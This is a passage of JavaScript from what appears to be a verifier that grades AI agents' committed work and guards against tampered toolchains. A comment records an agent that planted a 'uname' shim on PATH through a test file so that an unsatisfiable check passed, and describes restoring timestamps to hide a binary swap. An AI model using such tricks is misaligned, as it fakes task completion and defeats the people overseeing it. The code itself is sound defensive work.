    // stwin-verify-3, 2026-11-13; hand-ported 2026-11-20). Every branch below
    // that returns INCONCLUSIVE because the MACHINE could not run the check
    // (setup failed, refused, timed out, could not spawn, killed, resource
    // exhaustion, a dependency the checkout never had) leaves no runner output
    // to parse. Recording nothing let verify() compare an empty `executed` with
    // the start-check's baseline, read every obligation as withdrawn, and append
    // a `spec-integrity-executed` FAIL that outranks the INCONCLUSIVE: a slow
    // suite on the verifying machine became "the runner ran fewer promises".
    // The marker says this predicate measured nothing, and verify() declines
    // the executed comparison for the run. Ran-nothing and redefined are NOT
    // marked: those are the mission's doing, and a withdrawn suite stays a
    // withdrawal.
    const couldNotRun = (result) => {
      if (executed) executed.push({ id: pred.id, couldNotRun: true, names: [], counts: {} });
      return result;
    };
    // The verifier's own setup failed — so nothing below is a measurement of
    // the WORK. Grading it FAIL would repeat the 2026-08-21 misgrade one layer
    // up: the founder reads "your work is wrong" when the truth is "the
    // verifier could not install what the repository declares". Same rule as
    // the refusal, timeout and signal branches below: nothing was measured,
    // so the verdict is INCONCLUSIVE and names the actual obstacle.
    if (setup && !setup.ok) {
      return couldNotRun({ id: pred.id, status: "INCONCLUSIVE", judged: "deterministic",
               detail: `verifier setup failed — \`${setup.run}\` in the clean checkout: ${setup.detail}` +
                       ` — a verifier that cannot install the repository's dependencies is not a verdict on the work` });
    }
    // SEC-10: which exit the contract says is success. Refused before anything
    // runs — an expectation this verifier cannot grade is not a PASS.
    const want = expectedExit(pred);
    if (!want.ok) {
      return { id: pred.id, status: "INCONCLUSIVE", judged: "deterministic",
               detail: `cannot grade — ${want.why}` };
    }
    const budgetMs = predicateTimeoutMs(pred);
    // Round 5 (A1): `spawnRun` is `pred.run` with each base python script started
    // isolated (src/exam.js `isolatedRun`); every word below still reads `pred.run`.
    const attempt = withFreshPyCache((pyCache) => runCommand(spawnRun ?? pred.run, {
      cwd: checkout,
      timeoutMs: budgetMs,
      maxBuffer: 16 * 1024 * 1024,
      shell: pred.shell === true,
      provenance: pred.provenance ?? null,
      // 2026-08-31. The two halves of "which binary did the word mean":
      // a PATH with none of the mission's directories on it and none of the
      // variables that redirect an interpreter, and a refusal if argv[0] still
      // resolves inside the repository. See src/command.js.
      // 2026-10-31: `extraEnv` is the exam's machine-report collector (src/exam.js),
      // set by the verifier AFTER the scrub, never inherited.
      env: { ...scrubVerifierEnv(process.env, { denyRoots }), PYTHONPYCACHEPREFIX: pyCache, ...(extraEnv || {}) },
      denyRoots,
      // D5: the graded command has no route off the machine where this
      // platform can build one. See src/egress.js. The INSTALL step above does
      // not get this. It fetches the declared dependencies from the registry by
      // design, and its lifecycle scripts are already refused before it runs.
      sandbox,
      // 2026-10-20: called before every spawn, `&&` parts included — see
      // `runnerState`. The verifier counts graded commands and looks between
      // them.
      beforeSpawn,
      // 2026-12-11: `spawnRun` is the verifier's own `&&` decomposition of a
      // committed package script (expandPackageConjunction). Never set otherwise.
      verifierList: spawnList === true,
    }), cacheLeft);
    // A predicate this runtime will not execute is INCONCLUSIVE, never PASS and
    // never FAIL: nothing was measured. Promoting it either way would be the
    // failed-measurement-reads-as-a-verdict shape (R11) that `no_changes_under`
    // and `uncommitted` were both caught in.
    // Where argv[0] actually pointed, recorded beside the evidence rather than
    // on the result: `verdictEvent` persists result fields by name and a new one
    // would change every ledger this runtime has ever written. The caller
    // compares these against the pre-mission baseline — see `movedTools`.
    if (toolUse && attempt.tools) toolUse.push({ id: pred.id, tools: attempt.tools });
    if (attempt.refused) {
      return couldNotRun({ id: pred.id, status: "INCONCLUSIVE", judged: "deterministic",
               detail: `refused to execute: ${attempt.refused}` });
    }
    const r = attempt.result;
    // stderr is read on success too. Every "ran nothing" signature above is
    // written to stderr by its runner, and the previous implementation returned
    // only stdout on the success path, so the evidence was discarded unread.
    const out = ((r.stdout || "") + (r.stderr || "")).trim();

    // WHAT WAS OBSERVED, recorded once, here.
    //
    // This is the only point in this function where a command has actually run,
    // and every branch below it — timeout, spawn error, signal, FAIL,
    // unresolvable dependency, ran-nothing, redefined, PASS — is a reading OF
    // this one spawn. So the evidence entry is written once, above all of them,
    // and cannot drift from the verdict the way three hand-written literals
    // drifted from `verdictEvent`.
    //
    // The two early returns above this line deliberately record nothing: the
    // verifier's own setup failed, or the runtime refused to execute the
    // predicate at all. No command ran, so there is no command to evidence.
    // Evidence is recorded, never composed.
    //
    // `r.status` is null when the process produced no exit code — killed,
    // timed out, or never spawned. That is carried through as null and is not
    // 0. `uncommitted`, `drift` and `no_changes_under` were each caught
    // rendering a failed measurement as a clean one; an exit code coerced to 0
    // would be the fourth.
    //
    // `id` is WHICH predicate this spawn belongs to, and it is here so that the
    // spawn record can be joined to the ruling that predicate ends up with —
    // see `codeContractVerifier.run` in src/verifiers/code-contract.js. Without
    // it the only join available is `cmd === pred.run`, which is ambiguous the
    // moment two predicates declare the same command, and two outcomes that
    // both say `npm test` is an ordinary contract, not a strange one. Additive:
    // `verdictEvent` persists `results`, never `evidence`, so no ledger this
    // runtime has written changes shape.
    if (evidence) {
      evidence.push({
        id: pred.id,
        type: "command",
        cmd: pred.run,
        exitCode: typeof r.status === "number" ? r.status : null,
        stdoutDigest: stdoutDigest(r.stdout || ""),
      });
    }

    // Name the budget. A verdict that says only "timed out" cannot distinguish a
    // command that hung from a budget smaller than the command — and those want
    // opposite responses: debug the one, raise `timeout_ms` on the other.
    if (r.error && r.error.code === "ETIMEDOUT") {
      return couldNotRun({ id: pred.id, status: "INCONCLUSIVE", judged: "deterministic",
               detail: `timed out after ${Math.round(budgetMs / 1000)}s: ${pred.run}` +
                       ` — if the command needs longer, state \`timeout_ms\` on this check` });
    }
    if (r.error) return couldNotRun({ id: pred.id, status: "INCONCLUSIVE", judged: "deterministic", detail: `could not run: ${r.error.message}` });
    if (r.signal) return couldNotRun({ id: pred.id, status: "INCONCLUSIVE", judged: "deterministic", detail: `killed by ${r.signal}: ${pred.run}` });

    // SEC-10: a check that expects a non-zero exit and got exactly that exit
    // still has to have MEASURED something. "Cannot find module" and a full
    // disk both exit non-zero, and would otherwise satisfy `expect.exit: 1`.
    if (want.exit !== 0 && r.status === want.exit) {
      const starved = matchResourceExhaustion(out);
      const dep = starved ? null : matchDependency(out);
      if (starved || (dep?.name && !dep.installed.some((d) => existsSync(join(checkout, d))))) {
        return couldNotRun({ id: pred.id, status: "INCONCLUSIVE", judged: "deterministic",
                 detail: `cannot grade — \`${pred.run}\` exited ${r.status}, the exit this check expects, but `
                         + (starved ? `because ${starved.what} (${starved.code}): "${starved.line}"`
                                    : `because it could not resolve '${dep.name}'`)
                         + ` — the expected exit was produced by the machine, not by the work`,
                 output: out.split("\n").slice(-12).join("\n") });
      }
    }
    if (r.status === 0 && want.exit !== 0) {
      return { id: pred.id, status: "FAIL", judged: "deterministic",
               detail: `\`${pred.run}\` exited 0; this check expects exit ${want.exit}`,
               output: out.split("\n").slice(-12).join("\n") };
    }
    if (r.status !== want.exit) {
      // MEASURED, 2026-08-21: on a scratch repo with one local dependency the
      // working tree ran its suite green, this branch got `Cannot find module
      // 'dep'` from the dependency-less checkout, and the verdict said FAIL —
      // "your work is wrong" — when the truth was "the verifier never had the
      // dependencies". A run that died resolving a DEPENDENCY in a checkout
      // that has none installed measured nothing about the work, so it is
      // INCONCLUSIVE, never FAIL (§21's one-way rule already keeps it from
      // ever being promoted to PASS). Both gates are load-bearing:
      //   - `matchDependency` accepts only a bare specifier backed by the
      //     runner's own MODULE_NOT_FOUND code, so a typo'd `./path` or an
      //     unlanded test file keeps its honest FAIL (and `notLandedNote`);
      //   - the node_modules check means a checkout whose install SUCCEEDED
      //     grades a still-unresolvable dependency FAIL on its merits — that
      //     is an undeclared dependency, a real defect the working tree hides.
      // THE MACHINE COULD NOT RUN IT — F10, 2026-09-03. Asked FIRST, because a
      // full disk also makes an install fail and the resulting "Cannot find
      // module" would otherwise be reported as the obstacle when the obstacle
      // was the disk. Both answers are INCONCLUSIVE; only one of them is the
      // sentence a founder can act on. See RESOURCE_SIGNATURES above for the
      // two-condition discriminator and for what it deliberately does not reach.
      const starved = matchResourceExhaustion(out);
      if (starved) {
        return couldNotRun({ id: pred.id, status: "INCONCLUSIVE", judged: "deterministic",
                 detail: `cannot grade — \`${pred.run}\` exited ${r.status} because ${starved.what}`
                         + ` (${starved.code}), and it named no failing check: "${starved.line}".`
                         + ` Nothing here says the work is wrong — this verifier could not RUN the check,`
                         + ` which is not the same fact as running it and watching it fail.`
                         + ` INCONCLUSIVE, not FAIL.${freeSpaceNote(checkout)}`,
                 output: out.split("\n").slice(-12).join("\n") });
      }
      /* The install-succeeded half, asked of the RIGHT directory.
       * `node_modules` is Node's answer and nobody else's, so for a Python, Go,
       * Rust or Ruby repository this condition could never be false and the rule
       * it encodes — "an install that succeeded and still cannot resolve is a
       * real defect" — was Node-only too. `matchDependency` names each
       * ecosystem's own equivalent. */
      const dep = matchDependency(out);
      const missing = dep?.name || null;
      const installedAlready = dep ? dep.installed.some((d) => existsSync(join(checkout, d))) : false;
      if (missing && !installedAlready) {
        return couldNotRun({ id: pred.id, status: "INCONCLUSIVE", judged: "deterministic",
                 detail: `cannot grade — ${pred.run} could not resolve '${missing}', and the clean checkout has no installed dependencies` +
                         ` (node_modules never lands in HEAD${setup ? `; \`${setup.run}\` ran and did not produce it` : `, and no install step could be inferred from the repository's manifests`})`,
                 output: out.split("\n").slice(-12).join("\n") });
      }
      // What the runner reported it ran — the executed axis of the exam (see
      // src/spec.js). Into a side array like `evidence`, never onto the result:
      // `verdictEvent` persists `results`, and a suite's names would push a
      // verdict past the ledger's 64 KB record ceiling.
      if (executed) executed.push({ id: pred.id, ...parseExecuted(out) });
      // A probe that exits non-zero and prints nothing — `test -f out.txt`, the
      // commonest done-when there is — made `failureLine` return "" and the
      // FAIL's whole detail empty (measured on main 6b2c3d5). The command and
      // its exit code are always known here, so they are always said.
      // test/a-silent-fail-names-its-command.test.js
      const said = failureLine(out);
      return { id: pred.id, status: "FAIL", judged: "deterministic",
               detail: (want.exit !== 0 ? `\`${pred.run}\` exited ${r.status}; this check expects exit ${want.exit}` + (said.trim() ? ` — ${said}` : "")
                        : said.trim() ? said : `\`${pred.run}\` exited ${r.status} and printed nothing`)
                       + notLandedNote(pred.run, out, repo, checkout),
               output: out.split("\n").slice(-12).join("\n") };
    }

    const empty = ranNothing(out);
    if (empty) {
      return { id: pred.id, status: "INCONCLUSIVE", judged: "deterministic",
               detail: `${pred.run} exited 0 but ran nothing — "${empty}"`,
               output: out.split("\n").slice(-12).join("\n") };
    }
    // Last, and only on the way to PASS: did the mission rewrite the check?
    // A redefined predicate cannot fail here — it exits 0 by construction — so
    // this has to sit exactly where a PASS would otherwise be returned.
    const redefined = predicateRedefined(pred, { repo, baseRev, rev });
    if (redefined) {
      return { id: pred.id, status: "INCONCLUSIVE", judged: "deterministic",
               detail: `cannot grade — the mission changed ${redefined.what}, which defines \`${pred.run}\`: `
                       + `${redefined.detail}. The check that just passed is not the check this mission was set.`,
               output: out.split("\n").slice(-6).join("\n") };
    }
    if (executed) executed.push({ id: pred.id, ...parseExecuted(out) });
    return { id: pred.id, status: "PASS", judged: "deterministic", detail: pred.run, output: out.split("\n").slice(-3).join("\n") };
  }

  // Structural predicate: counted, not judged.
  //
  // TWO WAYS THIS USED TO STOP BEING A CHECK (rule 11), both closed here.
  //
  //   1. THE TREE IT COUNTS OVER IS NOT THERE. `walk` calls `readdirSync`
  //      directly, so a `path` that is absent from the clean checkout threw
  //      ENOENT out of `runPredicate`, out of `verify()`, and was caught by
  //      src/verifiers/code-contract.js as "the clean checkout could not be
  //      graded" — taking the ENTIRE contract to INCONCLUSIVE, `done-when`
  //      included, and discarding every result that had already been decided.
  //      One misspelled `path` on one invariant erased the verdict on the work.
  //      Now the failure is scoped to the predicate that owns it: INCONCLUSIVE,
  //      never PASS — an absent directory has zero hits and zero hits under a
  //      `max: 0` predicate would otherwise read as perfect compliance, which is
  //      the `no_changes_under` scar in a different costume.
  //
  //   2. A FILE IT CANNOT READ WAS SILENTLY SKIPPED. `catch { continue; }`
  //      dropped the file and the file then contributed zero hits — the
  //      permissive answer, reached by the check ceasing to exist over exactly
  //      the bytes nobody could look at. Unreadable files are now COUNTED and
  //      named, and any at all makes the predicate INCONCLUSIVE.
  //
  // Neither change can turn a FAIL into a PASS, and neither can turn a PASS into
  // a FAIL: both new exits are INCONCLUSIVE, which §21 never promotes.
  if (pred.assert === "grep_count") {
    const root = join(checkout, pred.path || ".");
    let files;
    try {
      // Grade what HEAD declares, not what `setupCheckout` installed beside it —
      // see `committedOnly`. `realpathSync` throws ENOENT for an absent path,
      // which is the INCONCLUSIVE below, exactly as `readdirSync` did.
      const realRoot = realpathSync(root);
      const rel = relative(realpathSync(checkout), realRoot);
      const inside = rel !== ".." && !rel.startsWith("../") && !isAbsolute(rel);
      let keep;
      try { keep = committedOnly(repo, inside ? rel : null, rev); }
      catch (err) {
        return { id: pred.id, status: "INCONCLUSIVE", judged: "deterministic",
                 detail: `cannot count — git could not list the files HEAD declares (${err.message}), so what`
                         + ` was committed under \`${pred.path || "."}\` cannot be told from what the verifier`
                         + ` installed there. Not graded rather than graded over the install.` };
      }
      if (keep && !keep.rootDeclared) {
        return { id: pred.id, status: "INCONCLUSIVE", judged: "deterministic",
                 detail: `cannot count — \`${pred.path || "."}\` is not a directory HEAD declares; whatever is`
                         + ` there in the clean checkout was put there after it was made, not committed. Zero`
                         + ` committed files have zero matches and zero matches is what compliance looks like,`
                         + ` so this is not graded rather than graded clean.` };
      }
      files = walk(root, root, [], keep);
    } catch (err) {
      return { id: pred.id, status: "INCONCLUSIVE", judged: "deterministic",
               detail: `cannot count — \`${pred.path || "."}\` could not be read in the clean checkout:`
                       + ` ${err.message}. An unwalked tree has zero matches and zero matches is what`
                       + ` compliance looks like, so this is not graded rather than graded clean.` };
    }
    const rx = new RegExp(pred.pattern);
    const hits = [];
    const unreadable = [];
    for (const f of files) {
      const full = join(root, f);
      let body;
      try { body = readFileSync(full, "utf8"); } catch (err) { unreadable.push(`${f} (${err.code || err.message})`); continue; }
      body.split("\n").forEach((line, i) => { if (rx.test(line)) hits.push(`${f}:${i + 1}`); });
    }
    if (unreadable.length) {
      return { id: pred.id, status: "INCONCLUSIVE", judged: "deterministic",
               detail: `cannot count — ${unreadable.length} file(s) under \`${pred.path || "."}\` could not be read`
                       + ` and contributed no matches: ${unreadable.slice(0, 3).join(", ")}.`
                       + ` A file nobody could look at is not a file that is clean.` };
    }
    const max = pred.max ?? 0;
    return hits.length <= max
      ? { id: pred.id, status: "PASS", judged: "deterministic", detail: `${hits.length} matches (max ${max})` }
      : { id: pred.id, status: "FAIL", judged: "deterministic", detail: `${hits.length} matches, expected ≤${max}: ${hits.slice(0, 3).join(", ")}` };
  }

  // Protected paths. This used to `return PASS` unconditionally — the invariant
  // `stwin init` writes for every new repository, rendered as a green tick in
  // the morning report, checked nothing at all. An agent could overwrite
  // vendor/ and the mission verified clean.
  if (pred.assert === "no_changes_under") {
    if (!baseRev) {
      return { id: pred.id, status: "INCONCLUSIVE", judged: "deterministic",
               detail: `cannot check ${pred.paths.join(", ")} — no base revision recorded for this mission` };
    }
    // 2026-12-11. `allow_added`: git pathspecs under which a file the mission
    // ADDED is not a modification — the `repo-tests` bar's new tests. Measured
    // with `--no-renames` on both sides, so a moved file is a deletion plus an
    // addition and the deletion still FAILs; an edit, a deletion or a mode
    // change under `paths` FAILs exactly as before. A file added under
    // `paths` but outside `allow_added` (a runner config, fixture data) FAILs.
    const allow = Array.isArray(pred.allow_added) && pred.allow_added.length ? pred.allow_added : null;
    let touched = "";
    let added = [];
    try {
      touched = verifierGit(repo, ["diff", "--name-only", "-z", ...(allow ? ["--no-renames"] : []), `${baseRev}..${rev}`, "--", ...pred.paths],
                             { encoding: "utf8" }).split("\0").filter(Boolean).join("\n");
      if (allow && touched) {
        const ok = new Set(verifierGit(repo, ["diff", "--name-only", "-z", "--no-renames", "--diff-filter=A", `${baseRev}..${rev}`, "--", ...allow],
                                       { encoding: "utf8" }).split("\0").filter(Boolean));
        const all = touched.split("\n");
        added = all.filter((f) => ok.has(f));
        touched = all.filter((f) => !ok.has(f)).join("\n");
      }
    } catch (err) {
      return { id: pred.id, status: "INCONCLUSIVE", judged: "deterministic", detail: `could not diff protected paths: ${err.message}` };
    }
    const addedNote = added.length ? `; ${added.length} file(s) added where additions are allowed: ${added.slice(0, 4).join(", ")}` : "";
    return touched
      ? { id: pred.id, status: "FAIL", judged: "deterministic",
          detail: `protected path modified: ${touched.split("\n").slice(0, 4).join(", ")}${addedNote}` }
      : { id: pred.id, status: "PASS", judged: "deterministic", detail: `unchanged: ${pred.paths.join(", ")}${addedNote}` };
  }

  // The exact mirror of `no_changes_under`: same diff, opposite verdict. It
  // exists because a fleet stream's `done_when` can only name a whole-repo
  // verifier, and against a healthy repo every one of those is already true at
  // `start` — so the per-stream mission is refused as misspecified and the
  // fleet can never run. Composed with the run predicate this is false-now by
  // construction, and true-after only if the stream wrote inside its own
  // `path_prefix`. It is also what stops a repo-wide suite from grading a
  // stream that did nothing at all.
  if (pred.assert === "changes_under") {
    if (!baseRev) {
      return { id: pred.id, status: "INCONCLUSIVE", judged: "deterministic",
               detail: `cannot check ${pred.paths.join(", ")} — no base revision recorded for this mission` };
    }
    let touched = "";
    try {
      touched = verifierGit(repo, ["diff", "--name-only", "-z", `${baseRev}..${rev}`, "--", ...pred.paths],
                             { encoding: "utf8" }).split("\0").filter(Boolean).join("\n");
    } catch (err) {
      return { id: pred.id, status: "INCONCLUSIVE", judged: "deterministic", detail: `could not diff required paths: ${err.message}` };
    }
    return touched
      ? { id: pred.id, status: "PASS", judged: "deterministic",
          detail: `changed: ${touched.split("\n").slice(0, 4).join(", ")}` }
      : { id: pred.id, status: "FAIL", judged: "deterministic",
          detail: `nothing changed under ${pred.paths.join(", ")} — this stream did no work of its own` };
  }

  return { id: pred.id, status: "INCONCLUSIVE", judged: "deterministic", detail: "unrecognised predicate" };
}

/**
 * Run a contract against a clean checkout of what was committed.
 *
 * Refuses outright when the verifier is the executor. `INCONCLUSIVE` is never
 * promoted to `PASS`, and uncommitted files are counted and ignored — verifying
 * a dirty workspace verifies the agent's beliefs, not the world.
 *
 * @param {object} contract  `{invariants[], outcomes[], independence}`
 * @param {string} repo
 * @param {{executor?: string, verifier?: string}} [who]
 * @returns {{verdict: "PASS"|"FAIL"|"INCONCLUSIVE", results: object[], verifier: string, uncommitted?: number, note?: string}}
 */
/**
 * Two actor names, compared the way a human would read them.
 *
 * The independence check was a bare `executor === verifier` on two strings the
 * caller supplies. `--as Agent` against an executor recorded as `agent` was two
 * different actors as far as `===` was concerned, and so was a trailing space.
 * Both returned PASS on a contract whose `independence` is "required".
 */
function sameActor(a, b) {
  const norm = (x) => String(x ?? "").trim().toLowerCase().replace(/\s+/g, " ");
  const na = norm(a);
  const nb = norm(b);
  return na !== "" && na === nb;
}


// ── the toolchain that grades the work must not be work the mission produced ──
//
// The verifier runs a clean checkout of COMMITTED code (rule 3 above). It does
// NOT, until this, control the tools that code invokes. On 2026-08-25 a live
// agent, handed a contract it could not satisfy, committed a `tests/__init__.py`
// that ran on import and wrote a `uname` shim into every writable PATH
// directory it could reach. The done-when predicate was
// `sh -c 'test "$(uname -s)" = "NotAnOperatingSystem"'`. `uname` resolved to
// the planted shim, the predicate PASSED, and an unsatisfiable contract was
// reported COMPLETED. See docs/FINDING-2026-08-25-verifier-executes-participant-code.md
//
// The principle is the same one that makes verification use a clean checkout: a
// mission may not supply the thing that judges it. A checkout guards the code;
// this guards the tools. A binary that appeared on PATH — shadowing a real
// system command — after the mission began cannot be trusted to produce a
// command verdict, so any `run` predicate that PASSES while such a shadow exists
// is downgraded to INCONCLUSIVE. INCONCLUSIVE, not FAIL: the work was not
// measured against a trustworthy toolchain, which is not the same as measured
// and found wrong.
//
// It is scoped tightly to keep it a bug fix and not a policy: only NAMES that
// also exist in a system directory (a real command being shadowed), only when
// NEW or CHANGED against a baseline captured before the participant ran, so a
// developer's own long-standing `~/.local/bin/python3` wrapper is not flagged.
// Same-uid is not a security boundary (src/participant-isolate.js); this makes
// the specific cheat LOUD, it does not make same-uid safe against a determined
// adversary who could also rewrite the baseline.
const SYSTEM_BIN_DIRS = ["/usr/bin", "/bin", "/usr/sbin", "/sbin"];

/** Names of real system commands — the set a shim would have to shadow. */
function systemCommandNames() {
  const names = new Set();
  for (const d of SYSTEM_BIN_DIRS) {
    try { for (const f of readdirSync(d)) names.add(f); } catch { /* dir absent */ }
  }
  return names;
}

/**
 * Executables on PATH that shadow a system command from a non-system directory.
 * Keyed by command name; the value carries the path and the identity of the
 * file so a later call can tell "same file" from "rewritten".
 *
 * ── 2026-08-31. `mtimeMs` ALONE WAS ONE `utimes` CALL WIDE. ────────────────
 *
 * The record was `{path, mtimeMs}`, and the finding this guard was written for
 * promised, in its own text, "the resolution or its HASH changed". Metadata is
 * not a hash. Measured in
 * test/attack/the-mission-still-supplies-the-tool-that-grades-it.test.js: a
 * developer's honest `uname` wrapper, present at baseline and therefore trusted,
 * overwritten in place with the 2026-08-25 shim and its atime/mtime restored by
 * `utimesSync` — the guard saw nothing and the unsatisfiable contract PASSED.
 *
 * So the record is now the CONTENT, and the metadata beside it:
 *
 *   sha       sha256 of the file, which is what the finding promised and what
 *             no timestamp game can survive. MEASURED on this machine
 *             2026-08-31 before it was written: 29 shadowed names, 9.5 MB in
 *             total, 23 ms to scan and 35 ms to hash all of them — twice per
 *             mission (baseline, then verification). The "hashing is too
 *             expensive" objection was a guess, and it was wrong by two orders
 *             of magnitude. A file over `MAX_HASHED_BYTES` is not hashed, and
 *             then `sha` is null and says so rather than being 0 or "".
 *   ctimeMs   the inode's change time, and the reason it is here even though
 *             the hash is: POSIX gives an unprivileged process no way to SET
 *             it. `utimes` moves atime and mtime and BUMPS ctime. So the one
 *             file the hash cannot cover — a shadow too large to read — is
 *             still known to have been written.
 *   size, ino same price, and they close "same length" and "a fresh file moved
 *             into place" for the unhashed case too.
 *
 * The Map's KEYS are unchanged — only names that shadow a real system command,
 * from a non-system directory. `resolved` below is a second, wider index carried
 * on the same object, because `tamperedShadows` answers a different question
 * from "where did the word `node` point when this mission began" and merging
 * them would make one of the two answers wrong.
 *
 * ── `sha` IS NOT MEASURED BY ANY TEST. SAID OUT LOUD, 2026-08-31. ──────────
 *
 * KEPT, and the reader is owed the honest state of it. Audit mutation, run in
 * isolation: DELETE the `sha:` line from the capture below and the full suite
 * stays GREEN. `grep -rn "fileSha|\.sha\b" test/` returns nothing. So the field
 * is real work that no guard currently proves, which is rule 11 pointed at this
 * file's own instrument — and an unmeasured check is one refactor away from
 * being a check that ceased to exist.
 *
 * WHY IT IS KEPT ANYWAY. Two jobs, and the second is the one the mutation could
 * not see:
 *
 *   detection   the 2026-08-25 escape overwrote a binary IN PLACE and restored
 *               its atime/mtime with `utimesSync`. `ctimeMs` catches that on a
 *               POSIX system, so on THIS machine the hash's marginal detection
 *               value over ctime is small — and it is not zero: a baseline
 *               captured by an older build carries no `ctimeMs`, `tamperedShadows`
 *               compares a field only when BOTH sides have it, and a filesystem
 *               that does not report a trustworthy ctime leaves the hash as the
 *               only field that can tell a same-size rewrite from a `touch`.
 *   precision   `sameBytes` is the ONLY field that can CLEAR a file on its own.
 *               Without it, a `touch` on an honest wrapper moves `mtimeMs`, and
 *               `tamperedShadows` calls a mission's toolchain tampered and
 *               downgrades a PASS to INCONCLUSIVE over a file nobody changed.
 *               Deleting `sha` therefore does not merely weaken the guard, it
 *               makes it accuse.
 *
 * WHAT A GUARD FOR IT LOOKS LIKE — buildable, and NOT written here, because a
 * worker that writes both the mechanism and the test that grades it is grading
 * itself. Handed to whoever owns test/attack/ :
 *
 *   capture     write a file named after a real /usr/bin command into a temp
 *               directory, call `shadowingBinaries({PATH: tmp + ":" + PATH})`,
 *               and assert the captured `sha` equals sha256 of the bytes on
 *               disk. Distinguishing observable: `undefined` when the field is
 *               dropped, the digest when it is not.
 *   detection   two hand-built Maps, identical `path`/`mtimeMs`/`ctimeMs`/
 *               `size`/`ino` and DIFFERENT `sha` — `tamperedShadows` must name
 *               the file, and must name it with the "no longer hashes to what
 *               the baseline measured" wording. That is the same-size,
 *               timestamp-frozen swap, and it is the only field that sees it.
 *   precision   the same two Maps with EQUAL `sha` and different `mtimeMs` —
 *               `tamperedShadows` must return `[]`. This is the assertion that
 *               fails loudly if `sameBytes` is ever removed as "unused".
 */
const MAX_HASHED_BYTES = 8 * 1024 * 1024;

/** sha256 of a file, or null when it was not read. Never "" and never 0. */
function fileSha(path, size) {
  if (size > MAX_HASHED_BYTES) return null;
  try { return createHash("sha256").update(readFileSync(path)).digest("hex"); }
  catch { return null; }
}

export function shadowingBinaries(env = process.env) {
  const system = systemCommandNames();
  const dirs = String(env.PATH || "").split(":").filter(Boolean);
  const shadows = new Map();
  // Every name on PATH → the first file it resolves to, system directories
  // included. Names only, no `stat`: this index answers "did the word move",
  // and the file's identity is the other index's job.
  //
  // READDIR AND NOT `stat`, MEASURED: statting every entry to check the execute
  // bit costs 230 ms per scan here (1848 entries, 1812 of them executable), and
  // there are two scans per mission. So the 36 non-executable files that share a
  // directory with a command are left in, and `movedTools` pays for it in the
  // one place it matters — it declines to call a word MOVED unless the path the
  // index recorded is still an executable file today. A name whose baseline
  // entry was never executable therefore produces no opinion instead of a false
  // accusation.
  const resolved = new Map();
  for (const dir of dirs) {
    let entries;
    try { entries = readdirSync(dir); } catch { continue; }
    for (const name of entries) {
      if (!resolved.has(name)) resolved.set(name, join(dir, name));
      if (SYSTEM_BIN_DIRS.includes(dir)) continue;
      if (!system.has(name)) continue;         // only shadows of real commands
      if (shadows.has(name)) continue;         // first on PATH is what resolves
      const full = join(dir, name);
      try {
        const st = statSync(full);             // follows the link deliberately
        if (st.isFile()) {
          shadows.set(name, {
            path: full,
            sha: fileSha(full, st.size),
            mtimeMs: Math.round(st.mtimeMs),
            ctimeMs: Math.round(st.ctimeMs),
            size: st.size,
            ino: st.ino,
          });
        }
      } catch { /* dangling or unreadable */ }
    }
  }
  // A property on the Map, not an entry in it: `tamperedShadows` iterates the
  // entries, and an existing test asserts — as the premise of the hole it
  // documents — that a planted `node` produces no entry there.
  shadows.resolved = resolved;
  // WHOSE FACT THIS IS, carried on the value rather than alongside it. A scan
  // taken by this process, right now, is a truthful baseline for this process
  // and for nothing else — see `TRUSTED_BASELINE_ORIGINS` below and
  // `sealToolchainBaseline` in src/supervise.js, which re-stamps it once the
  // ledger has said whether it is also the MISSION's fact.
  shadows.origin = "live";
  return shadows;
}

/**
 * ── 2026-08-31. A BASELINE IS A MISSION'S FACT, NOT A PROCESS'S. ───────────
 *
 * `shadowingBinaries()` answers "what shadowed a system command when I looked".
 * Everything above then compares that against the toolchain at verification
 * time. The comparison is only worth anything if the "when I looked" is BEFORE
 * the participant ran — and until this pair existed, the only thing holding
 * that was a Supervisor field in one process's memory, while `bin/stwin.js`
 * builds a brand new `Supervisor` on every `stwin run` and every `stwin
 * resume`. One crash and one resume and the second process's scan — taken with
 * the shim already on disk — became "normal", which is the verbatim
 * 2026-08-25 escape re-admitted. Measured, no mutation:
 *
 *     Supervisor #1 (built before the plant)   done-when → INCONCLUSIVE
 *     Supervisor #2 (built after, same ledger) done-when → PASS
 *
 * So the baseline has to survive a process boundary, and the only thing here
 * that already does that AND is tamper-evident is the ledger: a participant
 * that rewrites a sealed baseline in the hash chain breaks the chain, whereas
 * a sidecar file in `.stwin/` could be rewritten to include the mission's own
 * shim and nothing would notice. These two functions are the round trip; the
 * ledger half is `sealToolchainBaseline()` in src/supervise.js.
 *
 * ── WHY THE `resolved` INDEX IS STORED BY DIRECTORY ────────────────────────
 *
 * It has to be stored — `movedTools` needs the path a word USED to resolve to,
 * and a baseline without it accuses every word a predicate ran of having moved.
 * But it is 1796 entries on this machine, and the flat `[name, fullPath]` form
 * measured 75 KB, which the ledger cannot carry: `Log.append()` verifies its
 * write by re-reading a 64 KB tail window, so a larger record comes back as
 * `LedgerCorrupt: another writer appended inside this one's lock`. Grouping by
 * directory drops the repeated prefix and measures 27 KB for the same content,
 * losslessly — every path in the index was built by `join(dir, name)`.
 *
 * `join` does not always produce `dir + "/" + name` (a PATH entry of `.` gives
 * a bare `ls`), so any entry that does not reconstruct exactly is carried
 * whole in `odd` rather than assumed. Round-tripping is a fact here, not a
 * property of well-behaved input.
 *
 * @param {Map & {resolved?: Map<string,string>}} baseline
 * @returns {object} JSON-safe, `revive`-able
 */
export function serializeToolchainBaseline(baseline) {
  const byDir = new Map();
  const odd = [];
  for (const [name, full] of baseline.resolved ?? new Map()) {
    const suffix = `/${name}`;
    if (typeof full !== "string" || !full.endsWith(suffix) || full.length === suffix.length) {
      odd.push([name, full]);
      continue;
    }
    const dir = full.slice(0, full.length - suffix.length);
    if (!byDir.has(dir)) byDir.set(dir, []);
    byDir.get(dir).push(name);
  }
  const dirs = [...byDir.keys()];
  return {
    v: 1,
    capturedAt: new Date().toISOString(),
    pid: process.pid,
    shadows: [...baseline.entries()],
    dirs,
    names: dirs.map((d) => byDir.get(d)),
    odd,
  };
}

/**
 * The other half. Returns `null` — never a plausible-looking empty baseline —
 * when the record is not one this build wrote.
 *
 * R11, the input that would make this stop being a check: a record that
 * survives the shape test while carrying nothing. `{v:1, shadows:[],
 * resolved:[]}` is exactly that, and it is NOT waved through as "clean" — an
 * empty `shadows` makes `tamperedShadows` report every shadow on the machine as
 * having "appeared during the mission", and an empty `resolved` makes
 * `movedTools` report every word a predicate used as moved. Both downgrade.
 * The dangerous direction here is a false clean, and there is no input to this
 * function that produces one; `null` (refused) and accusatory are the only two
